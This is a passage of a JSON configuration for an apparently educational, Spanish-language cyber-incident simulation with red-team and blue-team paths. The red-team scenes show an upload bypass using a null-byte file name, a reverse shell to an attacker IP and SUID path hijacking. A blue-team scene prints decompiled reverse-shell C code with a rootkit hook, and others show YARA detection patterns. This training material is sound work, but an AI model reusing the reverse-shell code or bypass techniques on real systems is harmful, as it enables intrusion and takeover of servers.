          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_17",
      "title": "17. Despliegue de Regla en pfSense Edge",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "nft add rule ip filter input ip saddr 198.51.100.89 drop"
      },
      "items": [
        {
          "id": "txt_sc17_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Bloquea toda entrada desde el ASN atacante con nftables:\n'nft add rule ip filter input ip saddr 198.51.100.89 drop'",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc17",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "admin@edge-fw:~ (bash/nft)",
          "expected": "nft add rule ip filter input ip saddr 198.51.100.89 drop",
          "output": "[✓] Table 'filter' updated.\n[✓] Rule ID 881: drop packets from 198.51.100.89 on all interfaces.\n[SYN DROP]: 48 paquetes descartados en los últimos 3 segundos.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_18",
      "title": "18. Sinking DNS y Bloqueo de Dominio",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc18",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc18_bind",
          "type": "code",
          "x": 140,
          "y": 80,
          "width": 720,
          "title": "/etc/bind/zones/rpz.threats.zone (DNS Sinkhole)",
          "text": "; Redirección forzosa de dominios maliciosos a servidor de captura (Sinkhole)\nupdate-service-check.xyz   CNAME   sinkhole.corp.local.\n*.update-service-check.xyz CNAME   sinkhole.corp.local.\n\n; Los equipos infectados ahora resuelven la IP interna 10.0.99.99 bajo monitorización segura.",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc18",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "EVALUAR SALUD DE LA INFRAESTRUCTURA ➔",
          "bgColor": "#10b981",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_19",
      "title": "19. Infraestructura Asegurada",
      "bgColor": "#070a12",
      "bgType": "color",
      "transition": "fade",
      "fx": "grid",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc19",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc19_status",
          "type": "text",
          "x": 200,
          "y": 70,
          "width": 600,
          "text": "ESTADO: CONTENCIÓN COMPLETADA AL 100%",
          "fontSize": 22,
          "color": "#10b981",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc19_fw",
          "type": "pc",
          "x": 150,
          "y": 190,
          "name": "Edge Firewall (Bloqueando)",
          "ip": "203.0.113.1",
          "anim": {
            "type": "slide-left",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc19_web",
          "type": "pc",
          "x": 650,
          "y": 190,
          "name": "Servidor Web (Limpio)",
          "ip": "10.0.1.10",
          "anim": {
            "type": "slide-right",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "em_sc19_shield",
          "type": "emoji",
          "x": 470,
          "y": 220,
          "text": "🛡️",
          "fontSize": 64,
          "fx": {
            "type": "float",
            "amp": 0.6,
            "speed": 1.2
          },
          "anim": {
            "type": "zoom",
            "delay": 0.8,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc19",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "VER INFORME FINAL ➔",
          "bgColor": "#10b981",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.2,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_20",
      "title": "20. Informe de Resumen y Certificación",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#022c22",
      "bgAngle": 135,
      "transition": "fade",
      "fx": "stars",
      "duration": 10,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc20_replay",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc20_congrats",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "🎉 ¡INCIDENTE NEUTRALIZADO CON ÉXITO!",
          "fontSize": 26,
          "color": "#34d399",
          "fontFamily": "monospace",
          "anim": {
            "type": "slide-down",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "card_sc20_metrics",
          "type": "image",
          "x": 150,
          "y": 130,
          "width": 700,
          "height": 200,
          "text": "MÉTRICAS DEL EQUIPO DE RESPUESTA A INCIDENTES:\n--------------------------------------------------------------\n• MTTD (Tiempo medio de detección): 4 minutos\n• MTTR (Tiempo medio de remediación): 18 minutos\n• Exfiltración de datos sensibles: 0 Bytes\n• Servidores restaurados: 100%\n• IOCs añadidos a listas globales: 3 direcciones IP, 2 dominios, 1 hash",
          "bgColor": "#064e3b",
          "borderColor": "#10b981",
          "textColor": "#a7f3d0",
          "anim": {
            "type": "zoom",
            "delay": 0.5,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc20_replay",
          "type": "button",
          "x": 350,
          "y": 380,
          "width": 300,
          "height": 48,
          "text": "🔄 VOLVER A LA BIFURCACIÓN DE RUTAS",
          "bgColor": "#059669",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "confetti",
            "intensity": 1.5
          },
          "anim": {
            "type": "slide-up",
            "delay": 0.8,
            "duration": 0.5
          }
        }
      ],
      "branches": [
        {
          "btnId": "btn_sc20_replay",
          "targetSceneId": "sc_10",
          "label": "Volver al Selector de Rutas"
        }
      ]
    },
    {
      "id": "sc_21",
      "title": "21. [Red Team] Reconocimiento Pasivo & Fingerprinting",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "fade",
      "fx": "matrix",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc21",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc21_badge",
          "type": "text",
          "x": 350,
          "y": 50,
          "width": 300,
          "text": "⚔️ RUTA OFENSIVA // SIMULACIÓN RED TEAM",
          "fontSize": 13,
          "color": "#f87171",
          "bgColor": "rgba(239,68,68,0.2)",
          "borderColor": "#ef4444",
          "radius": 12,
          "fontFamily": "monospace",
          "anim": {
            "type": "slide-down",
            "delay": 0.1,
            "duration": 0.5
          }
        },
        {
          "id": "code_sc21_recon",
          "type": "code",
          "x": 120,
          "y": 110,
          "width": 760,
          "title": "nmap_service_scan.txt",
          "text": "PORT    STATE SERVICE VERSION\n80/tcp  open  http    nginx 1.18.0 (Ubuntu)\n|_http-title: Portal de Empleados - Acceso Restringido\n|_http-server-header: nginx/1.18.0\n|_http-methods: GET, POST, OPTIONS, PUT\n443/tcp open  ssl/http nginx 1.18.0\n| ssl-cert: Subject: commonName=portal.corp.local/organizationName=Corporation\n\n[CVE Detectada]: CVE-2023-38606 (Upload RCE en endpoint /api/legacy_upload)",
          "anim": {
            "type": "zoom",
            "delay": 0.3,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc21",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "PREPARAR SCRIPT EXPLOIT ➔",
          "bgColor": "#dc2626",
          "color": "#ffffff",
          "interact": {
            "hover": "tilt",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 0.9,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_22",
      "title": "22. [Red Team] Ejecución del Exploit RCE",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "python3 exploit.py -t 10.0.1.10 -p 4444"
      },
      "items": [
        {
          "id": "txt_sc22_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Lanza el exploit contra la máquina objetivo ejecutando:\n'python3 exploit.py -t 10.0.1.10 -p 4444'",
          "fontSize": 15,
          "color": "#f87171",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc22",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "kali@attacker-box:~ (zsh)",
          "expected": "python3 exploit.py -t 10.0.1.10 -p 4444",
          "output": "[*] Targeting http://10.0.1.10/api/legacy_upload ...\n[+] Multipart form payload injected (bypass filename: shell.php%00.png)\n[+] Shell uploaded at: http://10.0.1.10/uploads/shell.php\n[*] Triggering reverse payload connection to 198.51.100.89:4444 ...\n[+] Connection received from 10.0.1.10:52344!",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_23",
      "title": "23. [Red Team] Obtención de Reverse Shell",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "whoami && id"
      },
      "items": [
        {
          "id": "txt_sc23_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Verifica el usuario actual dentro del servidor con:\n'whoami && id'",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc23",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "www-data@srv-web-dmz:/var/www/html$ (sh)",
          "expected": "whoami && id",
          "output": "www-data\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\n\n[!] Privilegios limitados: Se requiere escalada local a root.",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_24",
      "title": "24. [Red Team] Escalada de Privilegios Local",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc24",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc24_suid",
          "type": "code",
          "x": 120,
          "y": 80,
          "width": 760,
          "title": "privesc_suid_check.sh",
          "text": "$ find / -perm -u=s -type f 2>/dev/null\n/usr/bin/passwd\n/usr/bin/sudo\n/opt/tools/backup_runner  <-- [VULNERABLE SUID BINARY]\n\n# Descompilación rápida: backup_runner ejecuta 'system(\"tar -czf ...\")' sin ruta absoluta!\n# Vector de explotación: PATH Hijacking con binario 'tar' malicioso.",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc24",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "COMPLETAR ESCALADA A ROOT ➔",
          "bgColor": "#dc2626",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_25",
      "title": "25. [Red Team] Pivoting con Chisel / SSH Tunnel",
      "bgColor": "#070a12",
      "bgType": "color",
      "transition": "slide-right",
      "fx": "grid",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc25",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "txt_sc25_title",
          "type": "text",
          "x": 180,
          "y": 60,
          "width": 640,
          "text": "Túnel SOCKS5 y Pivoting hacia Subred Interna",
          "fontSize": 22,
          "color": "#f87171",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc25_kali",
          "type": "pc",
          "x": 120,
          "y": 190,
          "name": "Attacker C2",
          "ip": "198.51.100.89",
          "anim": {
            "type": "slide-left",
            "delay": 0.4,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc25_pivot",
          "type": "pc",
          "x": 400,
          "y": 190,
          "name": "Pivot Host (Root)",
          "ip": "10.0.1.10",
          "anim": {
            "type": "zoom",
            "delay": 0.6,
            "duration": 0.5
          }
        },
        {
          "id": "pc_sc25_target",
          "type": "pc",
          "x": 680,
          "y": 190,
          "name": "Intranet DB",
          "ip": "10.0.2.50",
          "anim": {
            "type": "slide-right",
            "delay": 0.8,
            "duration": 0.5
          }
        },
        {
          "id": "em_sc25_tunnel",
          "type": "emoji",
          "x": 540,
          "y": 220,
          "text": "🚇",
          "fontSize": 44,
          "fx": {
            "type": "pulse",
            "amp": 0.5,
            "speed": 1.2
          },
          "anim": {
            "type": "zoom",
            "delay": 1,
            "duration": 0.5
          }
        },
        {
          "id": "btn_sc25",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "CAPTURAR FLAG FINAL ➔",
          "bgColor": "#dc2626",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1.4,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_26",
      "title": "26. [Red Team] Bandera Capturada: Root Compromise",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#450a0a",
      "bgAngle": 135,
      "transition": "zoom",
      "fx": "stars",
      "duration": 10,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc26_back",
        "expectedCommand": ""
      },
      "branches": [
        {
          "btnId": "btn_sc26_back",
          "targetSceneId": "sc_10",
          "label": "Volver al Selector de Rutas"
        }
      ],
      "items": [
        {
          "id": "txt_sc26_win",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "🏆 RUTA RED TEAM FINALIZADA CON ÉXITO",
          "fontSize": 26,
          "color": "#f87171",
          "fontFamily": "monospace",
          "anim": {
            "type": "slide-down",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "card_sc26_flag",
          "type": "image",
          "x": 150,
          "y": 130,
          "width": 700,
          "height": 180,
          "text": "🚩 FLAG OBTENIDA:\nFLAG{apt_full_chain_rce_privesc_pivot_pwned_2026}\n--------------------------------------------------------------\nHas demostrado el camino completo que toma una amenaza avanzada para pasar del perímetro expuesto a la infraestructura central.",
          "bgColor": "#7f1d1d",
          "borderColor": "#ef4444",
          "textColor": "#fecaca",
          "anim": {
            "type": "zoom",
            "delay": 0.5,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc26_back",
          "type": "button",
          "x": 350,
          "y": 380,
          "width": 300,
          "height": 48,
          "text": "🔄 VOLVER A LA BIFURCACIÓN DE RUTAS",
          "bgColor": "#991b1b",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "confetti",
            "intensity": 1.5
          },
          "anim": {
            "type": "slide-up",
            "delay": 0.8,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_27",
      "title": "27. [Blue Team] Volcado de Memoria RAM Volátil",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "lime-dump --output /evidence/ram.lime"
      },
      "items": [
        {
          "id": "txt_sc27_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Preserva la evidencia volátil sin alterar el estado del sistema con LiME:\n'lime-dump --output /evidence/ram.lime'",
          "fontSize": 15,
          "color": "#34d399",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc27",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "forensic@srv-web-dmz:~ (bash)",
          "expected": "lime-dump --output /evidence/ram.lime",
          "output": "[*] Kernel module LiME loaded.\n[*] Dumping physical memory: 4096 MB ...\n[########################################] 100% (148 MB/s)\n[✓] Memory dump saved: /evidence/ram.lime (MD5: 9e107d9d372bb6826bd81d3542a419d6)",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_28",
      "title": "28. [Blue Team] Análisis con Volatility 3",
      "bgColor": "#090d14",
      "bgType": "color",
      "transition": "zoom",
      "fx": "none",
      "duration": 10,
      "trigger": {
        "type": "terminal",
        "targetItemId": "",
        "expectedCommand": "vol -f /evidence/ram.lime linux.pslist"
      },
      "items": [
        {
          "id": "txt_sc28_inst",
          "type": "text",
          "x": 140,
          "y": 60,
          "width": 720,
          "text": "Analiza los procesos en memoria usando Volatility 3:\n'vol -f /evidence/ram.lime linux.pslist'",
          "fontSize": 15,
          "color": "#38bdf8",
          "fontFamily": "monospace",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "term_sc28",
          "type": "terminal",
          "x": 140,
          "y": 130,
          "width": 720,
          "title": "analyst@forensic-workstation:~ (bash)",
          "expected": "vol -f /evidence/ram.lime linux.pslist",
          "output": "OFFSET (V)          PID   PPID  COMM             CREATION TIME\n0xffff998877660000  1120  1     nginx            2026-10-09 01:00:00\n0xffff998877661000  4892  1120  nc               2026-10-09 03:14:18  <-- INTRUSION\n0xffff998877662000  4910  4892  .kworker_crypto  2026-10-09 03:14:25  <-- STEALTH PID\n\n[DETECTED]: El proceso 4910 no figura en /proc/ (Rootkit DKOM activo).",
          "anim": {
            "type": "zoom",
            "delay": 0.4,
            "duration": 0.6
          }
        }
      ]
    },
    {
      "id": "sc_29",
      "title": "29. [Blue Team] Timeline de Artefactos MFT y Archivos",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc29",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "card_sc29_mactime",
          "type": "image",
          "x": 120,
          "y": 70,
          "width": 760,
          "height": 260,
          "text": "⏱️ FORENSIC SUPER-TIMELINE (Plaso / Log2timeline)\n--------------------------------------------------------------\n03:14:18 UTC | MACB | /var/www/html/uploads/shell.php (Creado por nginx)\n03:14:22 UTC | M... | /tmp/.kworker_crypto (Descargado por curl)\n03:14:25 UTC | ..C. | /etc/cron.d/apache_healthcheck (Permisos 644)\n03:14:31 UTC | .A.. | /var/log/auth.log (Intento de acceso a clave id_rsa)\n\nConclusión forense: El tiempo de residencia inicial fue de apenas 13 segundos antes de afianzar persistencia.",
          "bgColor": "#064e3b",
          "borderColor": "#10b981",
          "textColor": "#6ee7b7",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc29",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "INGENIERÍA INVERSA AL BINARIO ➔",
          "bgColor": "#047857",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_30",
      "title": "30. [Blue Team] Desensamblado en Ghidra / Disassembly",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "fade",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc30",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc30_asm",
          "type": "code",
          "x": 140,
          "y": 80,
          "width": 720,
          "title": "ghidra_decompiled_main.c",
          "text": "undefined8 main(int argc, char **argv) {\n    int sock = socket(AF_INET, SOCK_STREAM, 0);\n    struct sockaddr_in serv_addr;\n    serv_addr.sin_family = AF_INET;\n    serv_addr.sin_port = htons(4444);\n    inet_pton(AF_INET, \"198.51.100.89\", &serv_addr.sin_addr);\n    \n    // Hooking de readdir para ocultar el propio PID\n    install_rootkit_hooks();\n    connect(sock, (struct sockaddr *)&serv_addr, sizeof(serv_addr));\n    dup2(sock, 0); dup2(sock, 1); dup2(sock, 2);\n    execve(\"/bin/sh\", NULL, NULL);\n    return 0;\n}",
          "anim": {
            "type": "zoom",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc30",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "GENERAR REGLA YARA DE DETECCIÓN ➔",
          "bgColor": "#059669",
          "color": "#ffffff",
          "interact": {
            "hover": "grow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_31",
      "title": "31. [Blue Team] Despliegue de Regla YARA de Detección",
      "bgColor": "#090d16",
      "bgType": "color",
      "transition": "slide-left",
      "fx": "none",
      "duration": 6,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc31",
        "expectedCommand": ""
      },
      "items": [
        {
          "id": "code_sc31_yara",
          "type": "code",
          "x": 140,
          "y": 80,
          "width": 720,
          "title": "/etc/yara/rules/malware_kworker.yar",
          "text": "rule APT_Linux_Kworker_Trojan {\n    meta:\n        author = \"SOC Incident Responder\"\n        description = \"Detects kworker_crypto stealth rootkit variant\"\n        date = \"2026-10-09\"\n    strings:\n        $s1 = \"/tmp/.kworker_crypto\" ascii\n        $s2 = \"install_rootkit_hooks\" ascii\n        $ip = \"198.51.100.89\" ascii\n        $hex = { 62 61 73 68 20 2d 69 20 3e 26 }\n    condition:\n        uint32(0) == 0x464c457f and (2 of ($s*) or ($ip and $hex))\n}",
          "anim": {
            "type": "fade",
            "delay": 0.2,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc31",
          "type": "button",
          "x": 370,
          "y": 440,
          "width": 260,
          "height": 46,
          "text": "FINALIZAR INFORME CISO ➔",
          "bgColor": "#10b981",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "bounce",
            "intensity": 1.2
          },
          "anim": {
            "type": "slide-up",
            "delay": 1,
            "duration": 0.5
          }
        }
      ]
    },
    {
      "id": "sc_32",
      "title": "32. [Blue Team] Certificación Forense & Hardening",
      "bgColor": "#090d16",
      "bgType": "gradient",
      "bgColor2": "#064e3b",
      "bgAngle": 135,
      "transition": "zoom",
      "fx": "stars",
      "duration": 10,
      "trigger": {
        "type": "button",
        "targetItemId": "btn_sc32_back",
        "expectedCommand": ""
      },
      "branches": [
        {
          "btnId": "btn_sc32_back",
          "targetSceneId": "sc_10",
          "label": "Volver al Selector de Rutas"
        }
      ],
      "items": [
        {
          "id": "txt_sc32_title",
          "type": "text",
          "x": 150,
          "y": 60,
          "width": 700,
          "text": "🛡️ ANÁLISIS FORENSE COMPLETADO",
          "fontSize": 26,
          "color": "#34d399",
          "fontFamily": "monospace",
          "anim": {
            "type": "slide-down",
            "delay": 0.2,
            "duration": 0.5
          }
        },
        {
          "id": "card_sc32_summary",
          "type": "image",
          "x": 150,
          "y": 130,
          "width": 700,
          "height": 180,
          "text": "DICTAMEN DEL INFORME PERICIAL:\n--------------------------------------------------------------\n• Cadena de custodia preservada bajo estándar ISO/IEC 27037.\n• Reglas YARA integradas en el EDR de todos los endpoints corporativos.\n• Cero persistencias remanentes tras el escaneo integral de memoria.\n• Hardening aplicado: AppArmor en Nginx y auditoría estricta de llamadas al sistema con auditd.",
          "bgColor": "#064e3b",
          "borderColor": "#10b981",
          "textColor": "#d1fae5",
          "anim": {
            "type": "zoom",
            "delay": 0.5,
            "duration": 0.6
          }
        },
        {
          "id": "btn_sc32_back",
          "type": "button",
          "x": 350,
          "y": 380,
          "width": 300,
          "height": 48,
          "text": "🔄 VOLVER A LA BIFURCACIÓN DE RUTAS",
          "bgColor": "#059669",
          "color": "#ffffff",
          "interact": {
            "hover": "glow",
            "click": "confetti",
            "intensity": 1.5
          },
          "anim": {
            "type": "slide-up",
            "delay": 0.8,
            "duration": 0.5
          }
        }
      ]
    }
  ]
};
